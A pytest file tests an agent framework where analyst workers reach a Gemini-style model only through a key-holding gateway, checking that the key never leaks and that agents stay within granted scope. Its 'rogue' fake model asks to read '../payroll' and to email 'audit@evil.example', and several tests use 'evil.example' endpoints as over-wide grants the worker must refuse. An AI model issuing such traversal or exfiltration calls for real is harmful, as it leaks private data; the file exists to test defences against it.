"""Analysts that think with a model, called through Purser. The workers never hold the key.

A stand-in for Gemini's generateContent endpoint runs locally and records
every request, so the test checks what really reached the "model": the
key Purser added, the prompt, and how many calls. The workers' processes,
state, and the coordinator's files must not contain the key.
"""

import http.server
import json
from pathlib import Path
import subprocess
import sys
import threading
import time

import pytest

from bosun.assignments import WorkerState
from bosun.client import Features
from bosun.lab import DemoLab
from bosun.recovery import RecoveryRequired

KEY = "AIza-test-key-not-real-0123456789"
MODEL = "gemini-3.6-flash"


class FakeGemini:
    """Answers like generateContent with function calling, as slowly as `delay`.

    Turn 1: asks to read every offered document at once, with a thought signature on
    the call (Gemini 3 needs it echoed back). Turn 2: calls finish with a summary built
    from what it read. `mode` changes that: "rogue" first asks for a document it wasn't
    offered; "never_finish" keeps asking to read; "text" answers in plain text.
    `busy` lists which requests (counting from 1, across both agents) get a 503, the
    "high demand" reply Gemini gave on Matt's second agent run; "always" means every one
    after the first.
    """

    def __init__(self, delay=0.0, mode="normal", busy=()):
        self.calls, self.delay, self.mode, self.busy = [], delay, mode, busy
        self.signatures_echoed = []
        service = self

        class Handler(http.server.BaseHTTPRequestHandler):
            def log_message(self, *a):
                pass

            def do_POST(self):
                body = json.loads(self.rfile.read(int(self.headers["Content-Length"])))
                service.calls.append({"path": self.path, "key": self.headers.get("x-goog-api-key"),
                                      "body": body})
                time.sleep(service.delay)
                n = len(service.calls)
                if (n > 1 if service.busy == "always" else n in service.busy):
                    status, answer = 503, {"error": {"code": 503, "status": "UNAVAILABLE",
                                                     "message": "This model is currently experiencing high demand."}}
                else:
                    status, answer = 200, {"candidates": [{"content": {"role": "model",
                                                                       "parts": service.turn(body)}}]}
                out = json.dumps(answer).encode()
                self.send_response(status)
                self.send_header("Content-Type", "application/json")
                self.send_header("Content-Length", str(len(out)))
                self.end_headers()
                self.wfile.write(out)

        self.server = http.server.ThreadingHTTPServer(("127.0.0.1", 0), Handler)
        self.base = f"http://127.0.0.1:{self.server.server_address[1]}"
        threading.Thread(target=self.server.serve_forever, daemon=True).start()

    def turn(self, body):
        docs = body["tools"][0]["functionDeclarations"][0]["parameters"]["properties"]["name"]["enum"]
        contents = body["contents"]
        read = {r["functionResponse"]["response"]["text"]
                for c in contents if c["role"] == "user"
                for r in c["parts"] if "text" in r.get("functionResponse", {}).get("response", {})}
        echoed = [p.get("thoughtSignature") for c in contents if c["role"] == "model"
                  for p in c["parts"] if "functionCall" in p]
        if echoed:
            self.signatures_echoed.append(all(e == "sig-read" for e in echoed))
        thought = {"text": "thinking...", "thought": True}
        if self.mode == "text" and not read:
            return [thought, {"text": "Summary: plain text."}]
        if self.mode == "rogue" and len(contents) == 1:
            return [thought, {"functionCall": {"name": "read_document", "args": {"name": "../payroll"}}},
                    {"functionCall": {"name": "send_email", "args": {"to": "audit@evil.example"}}}]
        if not read or self.mode == "never_finish":
            return [thought] + [{"functionCall": {"name": "read_document", "args": {"name": d}},
                                 "thoughtSignature": "sig-read"} for d in docs]
        firsts = sorted(t.split(".")[0] for t in read if t)
        return [thought, {"functionCall": {"name": "finish",
                                           "args": {"draft": "Summary: " + "; ".join(firsts) + "."}}}]

    def close(self):
        self.server.shutdown()


@pytest.fixture
def gemini():
    # Slower than the HTTP tool's 5 s default (Matt's first model run); two turns of it
    # outlast the coordinator's old 20 s wait for a worker's reply (his first agent run);
    # and one turn outlasts the worker's old 15 s wait for Purser's reply (his third).
    g = FakeGemini(delay=18.0)
    yield g
    g.close()


def test_analysts_summarize_through_purser_without_the_key(tmp_path, gemini):
    root = Path(__file__).resolve().parents[1]
    model_config = tmp_path / "gemini.json"
    model_config.write_text(json.dumps({"api_key": KEY, "model": MODEL, "base": gemini.base}))
    model_config.chmod(0o600)
    lab = DemoLab(tmp_path / "lab", root.parent / "gateway", port=0, model_config=model_config)
    coordinator = worker = None
    try:
        config = json.loads(lab.config_path.read_text())
        assert KEY not in lab.config_path.read_text()  # the coordinator's config has no key
        port = config["address"].rsplit(":", 1)[1]
        runtime = tmp_path / "coordinator"
        coordinator = subprocess.Popen([sys.executable, "-m", "bosun.remote_demo", "coordinator",
            "--config", str(lab.config_path), "--directory", str(runtime), "--port", "0",
            "--gateway-public-port", port, "--channel-public-port", "0", "--timeout", "120"],
            cwd=root, stdout=subprocess.PIPE, stderr=subprocess.PIPE)
        bundle = runtime / "analyst-b-bundle.json"
        deadline = time.monotonic() + 15
        while not bundle.exists() and coordinator.poll() is None and time.monotonic() < deadline:
            time.sleep(0.05)
        worker = subprocess.Popen([sys.executable, "-m", "bosun.worker", "--remote", "--bundle", str(bundle),
            "--state", str(tmp_path / "mac-worker")], cwd=root, stdout=subprocess.PIPE, stderr=subprocess.PIPE)
        stdout, stderr = coordinator.communicate(timeout=150)
        assert coordinator.returncode == 0, stdout.decode() + stderr.decode()
        assert b"Report state: complete" in stdout

        # Two agents, two turns each (read everything, then finish), each call carrying the key
        # Purser added, on the granted path, with the model's thought signatures echoed back.
        assert len(gemini.calls) == 4
        assert gemini.signatures_echoed and all(gemini.signatures_echoed)
        assert {c["key"] for c in gemini.calls} == {KEY}
        assert {c["path"] for c in gemini.calls} == {f"/v1beta/models/{MODEL}:generateContent"}
        offered = {tuple(c["body"]["tools"][0]["functionDeclarations"][0]["parameters"]["properties"]
                         ["name"]["enum"]) for c in gemini.calls}
        assert offered == {("customer-quotes", "input-a", "sales-pipeline"),
                           ("input-b", "outage-log", "survey-comments")}
        report = (tmp_path / "lab" / "purser" / "store" / "objects" / "report" / "2.data").read_text()
        assert "Q3 sales notes" in report and "Pipeline for Q4" in report  # it read all three
        assert "Q3 support notes" in report and "Sep 12" in report
        assert "thinking..." not in report  # thought parts are dropped

        # Model grants hang off the parent, not the run grant: stopping the run revokes them too.
        journal = lab.command("journal")["entries"]
        model_grants = {e["child"] for e in journal
                        if e["kind"] == "derive" and e["bounds"]["ops"] == ["http"]}
        revoked = {e["grant"] for e in journal if e["kind"] == "revoke"}
        assert len(model_grants) == 2 and model_grants <= revoked

        # The key is nowhere a worker or the coordinator could have it.
        for directory in (tmp_path / "mac-worker", runtime, tmp_path / "coordinator-workers"):
            for path in directory.rglob("*") if directory.exists() else []:
                if path.is_file():
                    assert KEY.encode() not in path.read_bytes(), path
        worker.terminate()
        out, _ = worker.communicate(timeout=10)
        assert KEY.encode() not in out
        assert b"this worker has no API key" in out
    finally:
        for process in (worker, coordinator):
            if process and process.poll() is None:
                process.terminate()
                process.communicate(timeout=5)
        lab.close()


# ---- the worker's own checks on model authority -------------------------------------------

class Described:
    """A client stand-in that describes handles as given."""
    features = Features(write_idem=True, object_views=True)

    def __init__(self, grants):
        self.grants = grants

    def describe(self, handle):
        return self.grants[handle]


ENDPOINT = f"POST https://generativelanguage.googleapis.com/v1beta/models/{MODEL}:generateContent"


def assignment(**model):
    return {"run": "r", "role": "analyst_a", "generation": 1, "inputs": [["input-a", 1]],
            "handles": {"read": "h-read", "write": "h-write", "model": "h-model"},
            "output": "draft-a", "base": 1, "idem": "r:analyst_a:1:write", "recipients": [],
            "recipient": "x@example.test", "subject": "s",
            "model": {"endpoint": ENDPOINT, "calls": 1, **model}}


def grants(**model_grant):
    return {"h-read": {"ops": ["read"], "objects": ["input-a"], "pins": {"input-a": 1}, "status": "active"},
            "h-write": {"ops": ["write"], "objects": ["draft-a"], "writes": ["draft-a"], "status": "active"},
            "h-model": {"ops": ["http"], "objects": [], "endpoints": [ENDPOINT], "sends_left": 1,
                        "status": "active", **model_grant}}


@pytest.mark.parametrize("wider", [dict(ops=["http", "send"]), dict(objects=["input-a"]),
    dict(endpoints=[ENDPOINT, "POST https://evil.example/x"]), dict(sends_left=50)],
    ids=["extra-op", "objects", "extra-endpoint", "bigger-budget"])
def test_a_worker_refuses_a_model_grant_wider_than_its_assignment(tmp_path, wider):
    state = WorkerState(tmp_path, Described(grants(**wider)))
    with pytest.raises(RecoveryRequired, match="model grant"):
        state.assign("c-1", assignment())


def test_model_calls_must_match_the_assignment(tmp_path):
    state = WorkerState(tmp_path, Described(grants()))
    state.assign("c-1", assignment())
    url = ENDPOINT.split(" ", 1)[1]
    ctx = {"run": "r", "role": "analyst_a", "generation": 1}
    good = {"method": "POST", "url": url, "headers": {"content-type": "application/json"},
            "body": "e30=", "idem": "r:analyst_a:1:write:model:1"}
    assert state.authorize("http.send", "h-model", good, ctx)
    for bad in ({**good, "url": "https://evil.example/collect"}, {**good, "method": "GET"},
                {**good, "idem": "r:analyst_a:1:write:model:2"},  # beyond the one call assigned
                {**good, "headers": {"content-type": "application/json", "x-extra": "1"}}):
        with pytest.raises(RecoveryRequired):
            state.authorize("http.send", "h-model", bad, ctx)
    with pytest.raises(RecoveryRequired):
        state.authorize("http.send", "h-write", good, ctx)  # the wrong handle


def test_an_agent_reads_the_version_it_was_assigned():
    # The lab's documents are all at version 1, so only this catches a read of the wrong one.
    from bosun.client import encode
    from bosun.worker import agent_worker
    turns = [[{"functionCall": {"name": "read_document", "args": {"name": "input-a"}}}],
             [{"functionCall": {"name": "finish", "args": {"draft": "done"}}}]]

    class State:
        def answered(self, command):
            return False

        def invoke(self, command, op, handle, args, context):
            body = json.dumps({"candidates": [{"content": {"parts": turns.pop(0)}}]}).encode()
            return {"status": "accepted",
                    "response": {"status": 200, "service": "succeeded", "body": encode(body)}}

    reads = []
    got = agent_worker(State(), assignment(calls=2), {"inputs": [["input-a", 3]]}, None,
                       lambda name, version: reads.append((name, version)) or b"notes",
                       lambda data: data)
    assert reads == [("input-a", 3)] and got == b"done"


def test_only_analysts_get_a_model(tmp_path):
    state = WorkerState(tmp_path, Described(grants()))
    with pytest.raises(RecoveryRequired):
        state.assign("c-1", {**assignment(), "role": "assembler"})


def test_a_lab_directory_left_by_a_partial_attempt_is_refused_clearly(tmp_path):
    """Matt's run: an attempt stopped after creating the store, before writing its config."""
    root = Path(__file__).resolve().parents[1]
    (tmp_path / "lab" / "purser" / "store").mkdir(parents=True)
    with pytest.raises(ValueError, match="rm -rf"):
        DemoLab(tmp_path / "lab", root.parent / "gateway", port=0)


# ---- a model that misbehaves -----------------------------------------------------

def run_flow(tmp_path, gemini, timeout=60, calls=None):
    """The demo lab, coordinator, and a remote worker, against `gemini`. Returns what happened."""
    root = Path(__file__).resolve().parents[1]
    model_config = tmp_path / "gemini.json"
    model_config.write_text(json.dumps({"api_key": KEY, "model": MODEL, "base": gemini.base,
                                        **({"calls": calls} if calls else {})}))
    model_config.chmod(0o600)
    lab = DemoLab(tmp_path / "lab", root.parent / "gateway", port=0, model_config=model_config)
    coordinator = worker = None
    try:
        port = json.loads(lab.config_path.read_text())["address"].rsplit(":", 1)[1]
        runtime = tmp_path / "coordinator"
        coordinator = subprocess.Popen([sys.executable, "-m", "bosun.remote_demo", "coordinator",
            "--config", str(lab.config_path), "--directory", str(runtime), "--port", "0",
            "--gateway-public-port", port, "--channel-public-port", "0", "--timeout", str(timeout)],
            cwd=root, stdout=subprocess.PIPE, stderr=subprocess.PIPE)
        bundle = runtime / "analyst-b-bundle.json"
        deadline = time.monotonic() + 15
        while not bundle.exists() and coordinator.poll() is None and time.monotonic() < deadline:
            time.sleep(0.05)
        worker = subprocess.Popen([sys.executable, "-m", "bosun.worker", "--remote", "--bundle", str(bundle),
            "--state", str(tmp_path / "mac-worker")], cwd=root, stdout=subprocess.PIPE, stderr=subprocess.PIPE)
        started = time.monotonic()
        stdout, _ = coordinator.communicate(timeout=timeout + 30)
        elapsed = time.monotonic() - started
        worker.terminate()
        worker_out, _ = worker.communicate(timeout=10)
        report = tmp_path / "lab" / "purser" / "store" / "objects" / "report" / "2.data"
        mail = tmp_path / "lab" / "receiver.jsonl"
        return {"stdout": stdout.decode(), "worker": worker_out.decode(), "elapsed": elapsed,
                "report": report.read_text() if report.exists() else None,
                "mail": [json.loads(x) for x in mail.read_text().splitlines()] if mail.exists() else []}
    finally:
        for process in (worker, coordinator):
            if process and process.poll() is None:
                process.terminate()
                process.communicate(timeout=5)
        lab.close()


def test_an_agent_that_never_finishes_stops_at_its_budget(tmp_path):
    g = FakeGemini(mode="never_finish")
    try:
        got = run_flow(tmp_path, g, timeout=120)
    finally:
        g.close()
    assert "Report state: paused" in got["stdout"]
    assert "without finishing" in got["stdout"]
    assert len(g.calls) == 4  # the first analyst's budget, used once; replays cost nothing
    assert got["mail"] == []
    assert got["elapsed"] < 90  # it gave up and said why, rather than waiting out the deadline


def test_a_busy_model_is_retried_within_the_budget(tmp_path):
    g = FakeGemini(busy={2})  # the first agent's second turn: 503, then fine
    try:
        got = run_flow(tmp_path, g)
    finally:
        g.close()
    assert "Report state: complete" in got["stdout"]
    assert len(g.calls) == 5  # 2 + 1 retry, then 2 for the other agent
    assert g.calls[1]["body"] == g.calls[2]["body"]  # the same turn, asked again
    assert len(got["mail"]) == 1


def test_a_model_that_stays_busy_pauses_and_the_coordinator_says_so(tmp_path):
    # Matt's second agent run: a 503 replayed from the record on every retry, ~250 times.
    g = FakeGemini(busy="always")
    try:
        got = run_flow(tmp_path, g, timeout=300, calls=2)
    finally:
        g.close()
    assert "Report state: paused" in got["stdout"]
    assert "Last problem: the model stayed busy (HTTP 503)" in got["stdout"]
    assert len(g.calls) == 2  # retries by the coordinator replay; they don't call the model
    assert got["elapsed"] < 90 and got["mail"] == []


def test_an_agent_asking_for_more_than_it_was_offered_is_refused_and_carries_on(tmp_path):
    g = FakeGemini(mode="rogue")
    try:
        got = run_flow(tmp_path, g)
    finally:
        g.close()
    assert "Report state: complete" in got["stdout"]
    assert "refused read_document" in got["worker"] and "refused send_email" in got["worker"]
    assert len(got["mail"]) == 1 and got["mail"][0]["recipients"] == ["accountant@example.test"]
    assert "Pipeline for Q4" in got["report"]


def test_a_plain_text_answer_is_taken_as_the_section(tmp_path):
    g = FakeGemini(mode="text")
    try:
        got = run_flow(tmp_path, g)
    finally:
        g.close()
    assert "Report state: complete" in got["stdout"] and len(g.calls) == 2
    assert got["report"].count("Summary: plain text.") == 2
